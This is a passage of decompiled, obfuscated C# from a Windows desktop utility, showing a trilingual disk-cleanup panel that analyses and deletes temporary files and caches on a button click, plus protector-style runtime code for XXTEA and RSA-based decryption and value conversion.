			catch (Exception exception)
			{
				_0008 = -2;
				_000E.SetException(exception);
				return;
			}
			_0008 = -2;
			_000E.SetResult();
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine _0008)
		{
			_000E.SetStateMachine(_0008);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine _0008)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(_0008);
		}
	}

	private sealed class _0005 : _0002_2006_2004._0008
	{
		private new string m__0008 = string.Empty;

		private new string m__000E = string.Empty;

		public new string _0008()
		{
			return this.m__0008;
		}

		public void _0008(string _0008)
		{
			this.m__0008 = _0008 ?? string.Empty;
			Invalidate();
		}

		public new string _000E()
		{
			return this.m__000E;
		}

		public void _000E(string _0008)
		{
			this.m__000E = _0008 ?? string.Empty;
			Invalidate();
		}

		protected override void _0008_2008_2006_2000_0008(Graphics _0008)
		{
			Font font = _0006_2006_200B._0008(26f, (_000F_0010)700);
			Font font2 = _0006_2006_200B._0008(13f, (_000F_0010)400);
			SolidBrush solidBrush = new SolidBrush(_000E_2001);
			try
			{
				SolidBrush solidBrush2 = new SolidBrush(_0006_2001);
				try
				{
					_0005_2007_200B._0008(_0008, this.m__0008, font, solidBrush, 0f, 0f, -0.5f);
					_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, this.m__000E, font2, _0006(), 0f), font2, solidBrush2, 0f, 38f);
				}
				finally
				{
					((IDisposable)solidBrush2).Dispose();
				}
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
		}
	}

	[StructLayout(LayoutKind.Auto)]
	private struct _0006 : IAsyncStateMachine
	{
		public int _0008;

		public AsyncVoidMethodBuilder _000E;

		public _000F_0016 _0006;

		private _000E _0003;

		private long _0002;

		private List<_0003_2000_200B._0008>.Enumerator _0005;

		private TaskAwaiter<long> _000F;

		private void MoveNext()
		{
			int num = _0008;
			_000F_0016 obj = _0006;
			try
			{
				if (num == 0)
				{
					goto IL_0098;
				}
				List<_0003_2000_200B._0008> list = default(List<_0003_2000_200B._0008>);
				if (obj.m__0006 == (_000F)2)
				{
					list = new List<_0003_2000_200B._0008>();
					List<_0003_2000_200B._0008>.Enumerator enumerator = obj.m__000E.GetEnumerator();
					try
					{
						while (enumerator.MoveNext())
						{
							_0003_2000_200B._0008 current = enumerator.Current;
							if (current._0003 && current._0005 > 0)
							{
								list.Add(current);
							}
						}
					}
					finally
					{
						if (num < 0)
						{
							((IDisposable)enumerator).Dispose();
						}
					}
					if (list.Count != 0)
					{
						obj.m__0006 = (_000F)3;
						obj._0002();
						_0002 = 0L;
						goto IL_0098;
					}
				}
				goto end_IL_000e;
				IL_0098:
				try
				{
					if (num != 0)
					{
						_0005 = list.GetEnumerator();
					}
					try
					{
						if (num != 0)
						{
							goto IL_0196;
						}
						TaskAwaiter<long> awaiter = _000F;
						_000F = default(TaskAwaiter<long>);
						num = (_0008 = -1);
						goto IL_013c;
						IL_013c:
						long result = awaiter.GetResult();
						if (!obj.IsDisposed)
						{
							_0002 += result;
							_0003._0008._0005 = 0L;
							_0003._0008._0003 = false;
							obj._0008_2001.Invalidate();
							_0003 = null;
							goto IL_0196;
						}
						goto end_IL_0098;
						IL_0196:
						if (_0005.MoveNext())
						{
							_0003_2000_200B._0008 current2 = _0005.Current;
							_0003 = new _000E();
							_0003._0008 = current2;
							awaiter = Task.Run((Func<long>)_0003._0008).GetAwaiter();
							if (!awaiter.IsCompleted)
							{
								num = (_0008 = 0);
								_000F = awaiter;
								_000E.AwaitUnsafeOnCompleted(ref awaiter, ref this);
								return;
							}
							goto IL_013c;
						}
					}
					finally
					{
						if (num < 0)
						{
							((IDisposable)_0005).Dispose();
						}
					}
					_0005 = default(List<_0003_2000_200B._0008>.Enumerator);
					goto IL_01cf;
					end_IL_0098:;
				}
				catch (Exception)
				{
					goto IL_01cf;
				}
				goto end_IL_000e;
				IL_01cf:
				if (!obj.IsDisposed)
				{
					obj.m__0003 = _0002;
					obj.m__0006 = (_000F)4;
					obj._0002();
				}
				end_IL_000e:;
			}
			catch (Exception exception)
			{
				_0008 = -2;
				_000E.SetException(exception);
				return;
			}
			_0008 = -2;
			_000E.SetResult();
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine _0008)
		{
			_000E.SetStateMachine(_0008);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine _0008)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(_0008);
		}
	}

	private sealed class _0008
	{
		public List<_0003_2000_200B._0008> _0008;

		internal void _0008()
		{
			for (int i = 0; i < this._0008.Count; i++)
			{
				this._0008[i]._0005 = _0003_2000_200B._0008(this._0008[i]);
			}
		}
	}

	private sealed class _000E
	{
		public _0003_2000_200B._0008 _0008;

		internal long _0008()
		{
			return _0003_2000_200B._000E(this._0008);
		}
	}

	private enum _000F
	{

	}

	private static readonly string[] m__0008 = new string[6] { "temp", "wupdate", "browser", "recycle", "thumbs", "prefetch" };

	private readonly List<_0003_2000_200B._0008> m__000E = new List<_0003_2000_200B._0008>();

	private _000F m__0006;

	private long m__0003;

	private _0005 m__0002;

	private _0002_2006_2004._0006_2004 m__0005;

	private _0002_2006_2004._0006_2004 m__000F;

	private _0002 _0008_2001;

	private static readonly Color _000E_2001 = Color.FromArgb(240, 240, 240);

	private static readonly Color _0006_2001 = Color.FromArgb(140, 140, 140);

	private static readonly Color _0003_2001 = Color.FromArgb(122, 122, 122);

	private static readonly Color _0002_2001 = Color.FromArgb(106, 106, 106);

	public _000F_0016()
	{
		BackColor = Color.FromArgb(10, 10, 10);
		DoubleBuffered = true;
		_0008();
	}

	private void _0008()
	{
		if (base.DesignMode)
		{
			return;
		}
		List<_0003_2000_200B._0008> list = _0003_2000_200B._0008();
		string[] array = _000F_0016.m__0008;
		foreach (string text in array)
		{
			foreach (_0003_2000_200B._0008 item in list)
			{
				if (item._0008 == text)
				{
					this.m__000E.Add(item);
				}
			}
		}
		foreach (_0003_2000_200B._0008 item2 in list)
		{
			if (!this.m__000E.Contains(item2))
			{
				this.m__000E.Add(item2);
			}
		}
		_0005 obj = new _0005();
		obj._0008(_0006_2007_2002._0008("Cleanup", "Limpeza", "Limpieza"));
		obj._000E(_0006_2007_2002._0008("Removes temp files and caches. No personal files.", "Remove temporários e caches. Nenhum arquivo pessoal.", "Elimina temporales y cachés. Ningún archivo personal."));
		obj.BackColor = BackColor;
		this.m__0002 = obj;
		base.Controls.Add(this.m__0002);
		this.m__0005 = new _0002_2006_2004._0006_2004
		{
			BackColor = BackColor
		};
		this.m__0005.Click += _0008;
		base.Controls.Add(this.m__0005);
		_0002_2006_2004._0006_2004 obj2 = new _0002_2006_2004._0006_2004();
		obj2._0008(_0008: true);
		obj2.BackColor = BackColor;
		this.m__000F = obj2;
		this.m__000F.Click += _000E;
		base.Controls.Add(this.m__000F);
		_0008_2001 = new _0002(this)
		{
			BackColor = BackColor
		};
		base.Controls.Add(_0008_2001);
		_0002();
	}

	private void _000E()
	{
		if (_0008_2001 != null && !_0008_200B_2002._0008())
		{
			int num = Math.Max(300, Math.Min(824, base.ClientSize.Width - 96));
			int num2 = Math.Max(0, (base.ClientSize.Width - num) / 2);
			int num3 = 20;
			int num4 = this.m__000F._0008();
			int num5 = this.m__0005._0008();
			int num6 = num3 + 56 - 36;
			this.m__000F._0008(num2 + num - num4, num6, num4, 36);
			this.m__0005._0008(num2 + num - num4 - 8 - num5, num6, num5, 36);
			this.m__0002._0008(num2, num3, Math.Max(1, num - num4 - num5 - 32), 56);
			num3 += 84;
			_0008_2001._0008(num2 - 8, num3, num + 8, _000F_0016._0002._0008(this.m__000E.Count));
		}
	}

	protected override void OnSizeChanged(EventArgs _0008)
	{
		base.OnSizeChanged(_0008);
		_000E();
	}

	protected override void OnVisibleChanged(EventArgs _0008)
	{
		base.OnVisibleChanged(_0008);
		if (base.Visible && !base.DesignMode)
		{
			_000E();
			_0006();
		}
	}

	private async void _0006()
	{
		_0008 obj = new _0008();
		if (this.m__0006 == (_000F)1 || this.m__0006 == (_000F)3)
		{
			return;
		}
		this.m__0006 = (_000F)1;
		foreach (_0003_2000_200B._0008 item in this.m__000E)
		{
			item._0003 = item._0006;
		}
		_0002();
		obj._0008 = this.m__000E;
		try
		{
			await Task.Run((Action)obj._0008);
		}
		catch (Exception)
		{
		}
		if (!base.IsDisposed)
		{
			this.m__0006 = (_000F)2;
			_0002();
		}
	}

	private async void _0003()
	{
		if (this.m__0006 != (_000F)2)
		{
			return;
		}
		List<_0003_2000_200B._0008> list = new List<_0003_2000_200B._0008>();
		foreach (_0003_2000_200B._0008 item in this.m__000E)
		{
			if (item._0003 && item._0005 > 0)
			{
				list.Add(item);
			}
		}
		if (list.Count == 0)
		{
			return;
		}
		this.m__0006 = (_000F)3;
		_0002();
		long num = 0L;
		try
		{
			foreach (_0003_2000_200B._0008 item2 in list)
			{
				_000E obj = new _000E
				{
					_0008 = item2
				};
				long num2 = await Task.Run((Func<long>)obj._0008);
				if (base.IsDisposed)
				{
					return;
				}
				num += num2;
				obj._0008._0005 = 0L;
				obj._0008._0003 = false;
				_0008_2001.Invalidate();
			}
		}
		catch (Exception)
		{
		}
		if (!base.IsDisposed)
		{
			this.m__0003 = num;
			this.m__0006 = (_000F)4;
			_0002();
		}
	}

	internal void _0008(int _0008)
	{
		if (this.m__0006 == (_000F)2 && _0008 >= 0 && _0008 < this.m__000E.Count && this.m__000E[_0008]._0005 > 0)
		{
			this.m__000E[_0008]._0003 = !this.m__000E[_0008]._0003;
			_0002();
		}
	}

	private long _0008()
	{
		long num = 0L;
		foreach (_0003_2000_200B._0008 item in this.m__000E)
		{
			if (item._0003 && item._0005 > 0)
			{
				num += item._0005;
			}
		}
		return num;
	}

	private long _000E()
	{
		long num = 0L;
		foreach (_0003_2000_200B._0008 item in this.m__000E)
		{
			num += item._0005;
		}
		return num;
	}

	private void _0002()
	{
		if (this.m__000F == null)
		{
			return;
		}
		if (base.InvokeRequired)
		{
			try
			{
				BeginInvoke(new Action(_0002));
				return;
			}
			catch
			{
				return;
			}
		}
		long num = _0008();
		switch (this.m__0006)
		{
		case (_000F)3:
			this.m__000F.Text = _0006_2007_2002._0008("Cleaning…", "Limpando…", "Limpiando…");
			this.m__000F.Enabled = false;
			break;
		case (_000F)4:
			this.m__000F.Text = _0006_2007_2002._0008("Done", "Concluído", "Listo");
			this.m__000F.Enabled = false;
			break;
		case (_000F)2:
			this.m__000F.Text = _0006_2007_2002._0008("Clean", "Limpar", "Limpiar") + " " + _0003_2000_200B._0008(num);
			this.m__000F.Enabled = num > 0;
			break;
		default:
			this.m__000F.Text = _0006_2007_2002._0008("Clean", "Limpar", "Limpiar");
			this.m__000F.Enabled = false;
			break;
		}
		bool flag = this.m__0006 == (_000F)1;
		this.m__0005.Text = (flag ? _0006_2007_2002._0008("Analyzing…", "Analisando…", "Analizando…") : _0006_2007_2002._0008("Analyze again", "Analisar de novo", "Analizar de nuevo"));
		this.m__0005.Enabled = !flag && this.m__0006 != (_000F)3;
		_000E();
		_0008_2001.Invalidate();
	}

	private void _0008(object _0008, EventArgs _000E)
	{
		_0006();
	}

	private void _000E(object _0008, EventArgs _000E)
	{
		_0003();
	}
}
internal sealed class _000F_2000 : _0003_2001
{
	private new _0005 m__0008;

	public _000F_2000()
		: base(2)
	{
	}

	public new _0005 _0008()
	{
		return this.m__0008;
	}

	public void _0008(_0005 _0008)
	{
		this.m__0008 = _0008;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		if (_0008._0008() == 2)
		{
			this._0008(((_000F_2000)_0008)._0008());
			return this;
		}
		throw new ArgumentOutOfRangeException();
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_000F_2000 obj = new _000F_2000();
		obj._0008(_0008());
		obj._0008(((_0005)this)._0008());
		return obj;
	}
}
internal static class _000F_2001
{
	private static uint _0008(uint _0008, uint _000E, uint _0006, int _0003, uint _0002, uint[] _0005)
	{
		return (((_0006 >> 5) ^ (_000E << 2)) + ((_000E >> 3) ^ (_0006 << 4))) ^ ((_0008 ^ _000E) + (_0005[(_0003 & 3) ^ _0002] ^ _0006));
	}

	public static void _0008(byte[] _0008, int _000E, int _0006, byte[] _0003)
	{
		if (_0008.Length != 0 && _0008.Length != 0)
		{
			if (_000E + _0006 > _0008.Length || _0006 % 4 != 0 || _0006 < 8)
			{
				throw new ArgumentException(_0006_001A._0008(588430449));
			}
			if (_0003 == null || _0003.Length > 16)
			{
				throw new ArgumentNullException(_0006_001A._0008(588430342));
			}
			uint[] array = new uint[_0006 / 4];
			_000F_2001._0008(_0008, _000E, _0006, array, 0);
			uint[] array2 = new uint[4];
			_000F_2001._0008(_0003, 0, _0003.Length, array2, 0);
			_000F_2001._0008(array, array2);
			_000F_2001._0008(array, 0, array.Length, _0008, _000E);
		}
	}

	private static void _0008(uint[] _0008, uint[] _000E)
	{
		int num = _0008.Length - 1;
		if (num < 1)
		{
			return;
		}
		uint num2 = _0008[num];
		uint num3 = 0u;
		int num4 = 6 + 52 / (num + 1);
		while (0 < num4--)
		{
			num3 += 2654435769u;
			uint num5 = (num3 >> 2) & 3u;
			int i;
			uint num6;
			for (i = 0; i < num; i++)
			{
				num6 = _0008[i + 1];
				num2 = (_0008[i] += _000F_2001._0008(num3, num6, num2, i, num5, _000E));
			}
			num6 = _0008[0];
			num2 = (_0008[num] += _000F_2001._0008(num3, num6, num2, i, num5, _000E));
		}
	}

	private static uint[] _0008(byte[] _0008, int _000E, int _0006, uint[] _0003, int _0002)
	{
		if (_000E + _0006 > _0008.Length)
		{
			throw new ArgumentException();
		}
		int num = _0006 / 4;
		if (_0002 + num > _0003.Length)
		{
			throw new ArgumentException();
		}
		int num2 = _000E + _0006;
		for (int i = _000E; i < num2; i += 4)
		{
			_0003[_0002 + (i - _000E) / 4] = (uint)(_0008[i] | (_0008[i + 1] << 8) | (_0008[i + 2] << 16) | (_0008[i + 3] << 24));
		}
		return _0003;
	}

	private static void _0008(uint[] _0008, int _000E, int _0006, byte[] _0003, int _0002)
	{
		if (_000E + _0006 > _0008.Length)
		{
			throw new ArgumentException();
		}
		int num = _0006 * 4;
		if (_0002 + num > _0003.Length)
		{
			throw new ArgumentException();
		}
		int num2 = _0002 + num;
		for (int i = _0002; i < num2; i += 4)
		{
			uint num3 = _0008[(i - _0002) / 4 + _000E];
			_0003[i] = (byte)num3;
			_0003[i + 1] = (byte)(num3 >> 8);
			_0003[i + 2] = (byte)(num3 >> 16);
			_0003[i + 3] = (byte)(num3 >> 24);
		}
	}
}
internal static class _000F_2002
{
	[SecurityCritical]
	public sealed class _0006 : SafeHandleZeroOrMinusOneIsInvalid
	{
		public override bool IsInvalid => handle == IntPtr.Zero;

		public _0006()
			: base(ownsHandle: true)
		{
		}

		protected override bool ReleaseHandle()
		{
			return _0008(handle) == 0;
		}
	}

	[SecurityCritical]
	public sealed class _0008 : SafeHandleZeroOrMinusOneIsInvalid
	{
		public override bool IsInvalid => handle == IntPtr.Zero;

		public _0008()
			: base(ownsHandle: true)
		{
		}

		protected override bool ReleaseHandle()
		{
			return _0008(handle) == 0;
		}
	}

	public struct _000E
	{
		public uint _0008;

		public int _000E;

		public int _0006;

		public int _0003;

		public int _0002;

		public int _0005;
	}

	public static void _0008(uint _0008)
	{
		if (_0008 != 0)
		{
			uint num = _0008;
			throw new InvalidOperationException(num.ToString());
		}
	}

	[DllImport("ncrypt.dll", EntryPoint = "NCryptFreeObject")]
	public static extern uint _0008(IntPtr _0008);

	[DllImport("ncrypt.dll", EntryPoint = "NCryptEncrypt")]
	public static extern uint _0008(_0006 _0008, [MarshalAs(UnmanagedType.LPArray)] byte[] _000E, int _0006, IntPtr _0003, [MarshalAs(UnmanagedType.LPArray)] byte[] _0002, int _0005, out int _000F, int _0008_2001);

	[DllImport("ncrypt.dll", CharSet = CharSet.Unicode, EntryPoint = "NCryptImportKey")]
	public static extern uint _0008(_0008 _0008, IntPtr _000E, string _0006, IntPtr _0003, out _0006 _0002, [MarshalAs(UnmanagedType.LPArray)] byte[] _0005, int _000F, uint _0008_2001);

	[DllImport("ncrypt.dll", CharSet = CharSet.Unicode, EntryPoint = "NCryptOpenStorageProvider")]
	public static extern uint _0008(out _0008 _0008, string _000E, uint _0006);
}
internal static class _000F_2003
{
	private static readonly _0005_200B m__0008 = _0005_200B._000E(65537uL);

	private static readonly _0008_2000 _000E = new _0008_2000();

	public static Stream _0008(Stream _0008, byte[] _000E, string _0006)
	{
		byte[] array = Convert.FromBase64String(_0006);
		byte[] array2 = new byte[_000E.Length + array.Length];
		Buffer.BlockCopy(_000E, 0, array2, 0, _000E.Length);
		Buffer.BlockCopy(array, 0, array2, _000E.Length, array.Length);
		_0005_200B obj = new _0005_200B(1, array2);
		_0002_2009 obj2 = new _0002_2009(_0008: false, obj, _000F_2003.m__0008);
		_0002_2002 obj3 = new _0002_2002(new _0003_2005(_0008: false, obj2));
		_0005_2001_2000 obj4 = new _0005_2001_2000();
		obj4._0008(obj3._0003_2004_2008_2006_2000_000E());
		_0005_2001_2000 obj5 = obj4;
		return new _0005_2006(new _0008_2004_2000(_0008, obj3), obj5, _000F_2003._000E);
	}
}
[_0002_2005]
internal struct _000F_2004
{
	public readonly int _0008;

	public _000F_2004(int _0008)
	{
		this._0008 = _0008;
	}
}
internal struct _000F_2005
{
	private int m__0008;

	private readonly byte _000E;

	public _000F_2005(int _0008, byte _000E)
	{
		this._0008(_0008);
		this._000E = _000E;
	}

	[_0002_2005]
	public int _0008()
	{
		return this.m__0008;
	}

	public void _0008(int _0008)
	{
		this.m__0008 = _0008;
	}

	[_0002_2005]
	public byte _0008()
	{
		return _000E;
	}

	public override bool Equals(object _0008)
	{
		if (_0008 is _000F_2005 obj)
		{
			return this._0008(obj);
		}
		return false;
	}

	public bool _0008(_000F_2005 _0008)
	{
		return _0008._0008() == this._0008();
	}

	public static bool operator ==(_000F_2005 _0008, _000F_2005 _000E)
	{
		return _0008._0008(_000E);
	}

	public static bool operator !=(_000F_2005 _0008, _000F_2005 _000E)
	{
		return !(_0008 == _000E);
	}

	public override int GetHashCode()
	{
		return this._0008().GetHashCode();
	}

	public override string ToString()
	{
		return this._0008().ToString();
	}
}
internal static class _000F_2006
{
	private static volatile int m__0008;

	private static volatile int _000E;

	public static void _0008(ref byte _0008)
	{
		_0008 = (byte)_000F_2006.m__0008;
		_000E = _0008;
	}

	public static void _0008(ref int _0008)
	{
		_0008 = _000F_2006.m__0008;
		_000E = _0008;
	}

	public static void _0008(ref long _0008)
	{
		_0008 = _000F_2006.m__0008;
		_000E = (int)_0008;
	}

	public static void _0008(ref char _0008)
	{
		_0008 = (char)_000F_2006.m__0008;
		_000E = _0008;
	}

	public static void _0008(Array _0008, int _000E, int _0006)
	{
		Array.Clear(_0008, _000E, _0006);
	}

	public static void _0008(Array _0008)
	{
		_000F_2006._0008(_0008, 0, _0008.GetLength(0));
	}
}
internal sealed class _000F_2007 : _0005
{
	private new float m__0008;

	public _000F_2007()
		: base(22)
	{
	}

	public new float _0008()
	{
		return this.m__0008;
	}

	public void _0008(float _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		this._0008(Convert.ToSingle(_0008));
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_000F_2007 obj = new _000F_2007();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 22:
			this._0008(((_000F_2007)_0008)._0008());
			break;
		case 12:
			this._0008((int)((_0002_2001_2000)_0008)._0008());
			break;
		case 26:
			this._0008(((_0006_2008)_0008)._0008());
			break;
		case 1:
			this._0008(((_000F)_0008)._0008());
			break;
		case 13:
			this._0008(((_000E_2009)_0008)._0008());
			break;
		case 17:
			this._0008(((_000E_2003)_0008)._0008());
			break;
		case 16:
			this._0008((int)((_0008_2006)_0008)._0008());
			break;
		case 3:
			this._0008(((_000F_2008)_0008)._0008());
			break;
		case 14:
			this._0008(((_0006_200B)_0008)._0008());
			break;
		case 8:
			this._0008((float)((_0005_2009)_0008)._0008());
			break;
		case 19:
			this._0008(Convert.ToSingle(((_0008_0003)_0008)._0008()));
			break;
		case 7:
			this._0008((float)((_0008_200A)_0008)._0008());
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal sealed class _000F_2008 : _0005
{
	private new uint m__0008;

	public _000F_2008()
		: base(3)
	{
	}

	public new uint _0008()
	{
		return this.m__0008;
	}

	public void _0008(uint _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		if (_0008 is short)
		{
			this._0008((uint)(short)_0008);
		}
		else if (_0008 is int)
		{
			this._0008((uint)(int)_0008);
		}
		else if (_0008 is long)
		{
			this._0008((uint)(long)_0008);
		}
		else if (_0008 is ulong)
		{
			this._0008((uint)(ulong)_0008);
		}
		else if (_0008 is float)
		{
			this._0008((uint)(float)_0008);
		}
		else if (_0008 is double)
		{
			this._0008((uint)(double)_0008);
		}
		else
		{
			this._0008(Convert.ToUInt32(_0008));
		}
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_000F_2008 obj = new _000F_2008();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 15:
			this._0008(Convert.ToByte(((_0008_2001_2000)_0008)._0008()));
			break;
		case 12:
			this._0008(((_0002_2001_2000)_0008)._0008());
			break;
		case 26:
			this._0008((uint)((_0006_2008)_0008)._0008());
			break;
		case 1:
			this._0008((uint)((_000F)_0008)._0008());
			break;
		case 17:
			this._0008((uint)((_000E_2003)_0008)._0008());
			break;
		case 16:
			this._0008(((_0008_2006)_0008)._0008());
			break;
		case 3:
			this._0008(((_000F_2008)_0008)._0008());
			break;
		case 13:
			this._0008((uint)((_000E_2009)_0008)._0008());
			break;
		case 14:
			this._0008((uint)((_0006_200B)_0008)._0008());
			break;
		case 19:
			this._0008(Convert.ToUInt32(((_0008_0003)_0008)._0008()));
			break;
		case 7:
			this._0008(Convert.ToUInt32(((_0008_200A)_0008)._0008()));
			break;
		case 0:
			this._0008((uint)(int)((_0005_2003)_0008)._0008());
			break;
		case 20:
			this._0008((uint)((_0003_2006)_0008)._0008());
			break;
		case 22:
			this._0008((uint)((_000F_2007)_0008)._0008());
			break;
		case 8:
			this._0008((uint)((_0005_2009)_0008)._0008());
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal sealed class _000F_2009
{
	private sealed class _0008
	{
		public byte[] _0008;

		public bool _000E;

		public _0008()
		{
		}

		public _0008(byte[] _0008, int _000E, int _0006, bool _0003)
		{
			this._0008(_0008, _000E, _0006, _0003);
		}

		public void _0008(byte[] _0008, int _000E, int _0006, bool _0003)
		{
			this._0008 = new byte[_0006];
			Buffer.BlockCopy(_0008, _000E, this._0008, 0, _0006);
			this._000E = _0003;
		}
	}

	private readonly object m__0008 = new object();

	private _0003_2008[] m__000E;

	private Dictionary<int, _0003_2008> m__0006;

	private volatile bool _0003;

	private _0005_2001_2000 _0002;

	private Dictionary<int, WeakReference> _0005;

	private object _000F;

	private int _0008_2001;

	private object[] _000E_2001;

	private int _0006_2001;

	public _000F_2009(_0005_2001_2000 _0008)
	{
		_0002 = _0008;
	}

	private void _0008()
	{
		if (_0003)
		{
			return;
		}
		lock (this.m__0008)
		{
			if (!_0003)
			{
				this.m__000E = new _0003_2008[_0002._0006()];
				for (int i = 0; i < _0002._0006(); i++)
				{
					this.m__000E[i] = new _0003_2008();
				}
				this.m__0006 = new Dictionary<int, _0003_2008>();
				_0005 = new Dictionary<int, WeakReference>();
				_000F = new object();
				_0008_2001 = _0002._0003();
				_000E_2001 = new object[_0002._0002()];
				_0003 = true;
			}
		}
	}

	public void _0008(_0003_2008 _0008)
	{
		this._0008();
		lock (this.m__0008)
		{
			if (this.m__0006.TryGetValue(_0008._000E, out var value) && value != null)
			{
				value._0003 = _0008._0003;
				return;
			}
			int num = 0;
			DateTime dateTime = this.m__000E[0]._0003;
			for (int i = 1; i < _0002._0006(); i++)
			{
				if (this.m__000E[i]._0003 < dateTime)
				{
					num = i;
				}
			}
			value = this.m__000E[num];
			if (value._0008 == null)
			{
				value._0008 = new byte[_0002._0008()];
			}
			else
			{
				this.m__0006[value._000E] = null;
			}
			this._0008(_0008, value);
			this.m__0006[value._000E] = value;
			if (this.m__0006.Count > _0002._0006() * 2)
			{
				_000E();
			}
		}
	}

	private void _000E()
	{
		Dictionary<int, _0003_2008> dictionary = this.m__0006;
		List<int> list = new List<int>();
		foreach (KeyValuePair<int, _0003_2008> item in dictionary)
		{
			if (item.Value == null)
			{
				list.Add(item.Key);
			}
		}
		foreach (int item2 in list)
		{
			dictionary.Remove(item2);
		}
	}

	public bool _0008(int _0008, ref _0003_2008 _000E)
	{
		if (!_0003)
		{
			return false;
		}
		lock (this.m__0008)
		{
			if (this.m__0006.TryGetValue(_0008, out var value) && value != null)
			{
				this._0008(value, _000E);
				return true;
			}
		}
		return false;
	}

	private void _0008(_0003_2008 _0008, _0003_2008 _000E)
	{
		_0008._0003 = DateTime.UtcNow;
		_000E._000E = _0008._000E;
		_000E._0006 = _0008._0006;
		_000E._0003 = _0008._0003;
		Buffer.BlockCopy(_0008._0008, 0, _000E._0008, 0, _0002._0008());
	}

	private void _0008(object _0008)
	{
		for (int i = 0; i < _000E_2001.Length; i++)
		{
			if (_000E_2001[i] == _0008)
			{
				return;
			}
		}
		_000E_2001[_0006_2001] = _0008;
		_0006_2001++;
		if (_0006_2001 == _000E_2001.Length)
		{
			_0006_2001 = 0;
		}
	}

	private void _0006()
	{
		if (_0005.Count < _0008_2001)
		{
			return;
		}
		Dictionary<int, WeakReference> dictionary = new Dictionary<int, WeakReference>();
		foreach (KeyValuePair<int, WeakReference> item in _0005)
		{
			if (item.Value.IsAlive)
			{
				dictionary.Add(item.Key, item.Value);
			}
		}
		_0005 = dictionary;
		_0008_2001 = Math.Max(dictionary.Count * 2, 10);
	}

	public void _0008(int _0008, byte[] _000E, int _0006, int _0003, bool _0002)
	{
		this._0008();
		lock (_000F)
		{
			_0008 obj;
			if (_0005.TryGetValue(_0008, out var value))
			{
				obj = value.Target as _0008;
				if (obj != null)
				{
					if (obj._0008.Length < _0003)
					{
						obj._0008(_000E, _0006, _0003, _0002);
					}
					goto IL_0074;
				}
			}
			this._0006();
			obj = new _0008(_000E, _0006, _0003, _0002);
			_0005[_0008] = new WeakReference(obj);
			goto IL_0074;
			IL_0074:
			this._0008(obj);
		}
	}

	public bool _0008(int _0008, byte[] _000E, int _0006, int _0003, out int _0002)
	{
		_0002 = 0;
		if (!this._0003)
		{
			return false;
		}
		lock (_000F)
		{
			if (!_0005.TryGetValue(_0008, out var value))
			{
				return false;
			}
			if (!(value.Target is _0008 obj))
			{
				return false;
			}
			int num = obj._0008.Length;
			_0002 = _0003;
			if (num < _0003)
			{
				if (!obj._000E)
				{
					return false;
				}
				_0002 = num;
			}
			Buffer.BlockCopy(obj._0008, 0, _000E, _0006, _0002);
			this._0008(obj);
			return true;
		}
	}
}
internal static class _000F_200A
{
	public static int _0008(int _0008)
	{
		return _0008 & -16777216;
	}
}
internal static class _000F_200B
{
	public static bool _0008(int[] _0008, int[] _000E)
	{
		if (_0008 == _000E)
		{
			return true;
		}
		if (_0008 == null || _000E == null)
		{
			return false;
		}
		if (_0008.Length != _000E.Length)
		{
			return false;
		}
		for (int i = 0; i < _0008.Length; i++)
		{
			if (_0008[i] != _000E[i])
			{
				return false;
			}
		}
		return true;
	}
}
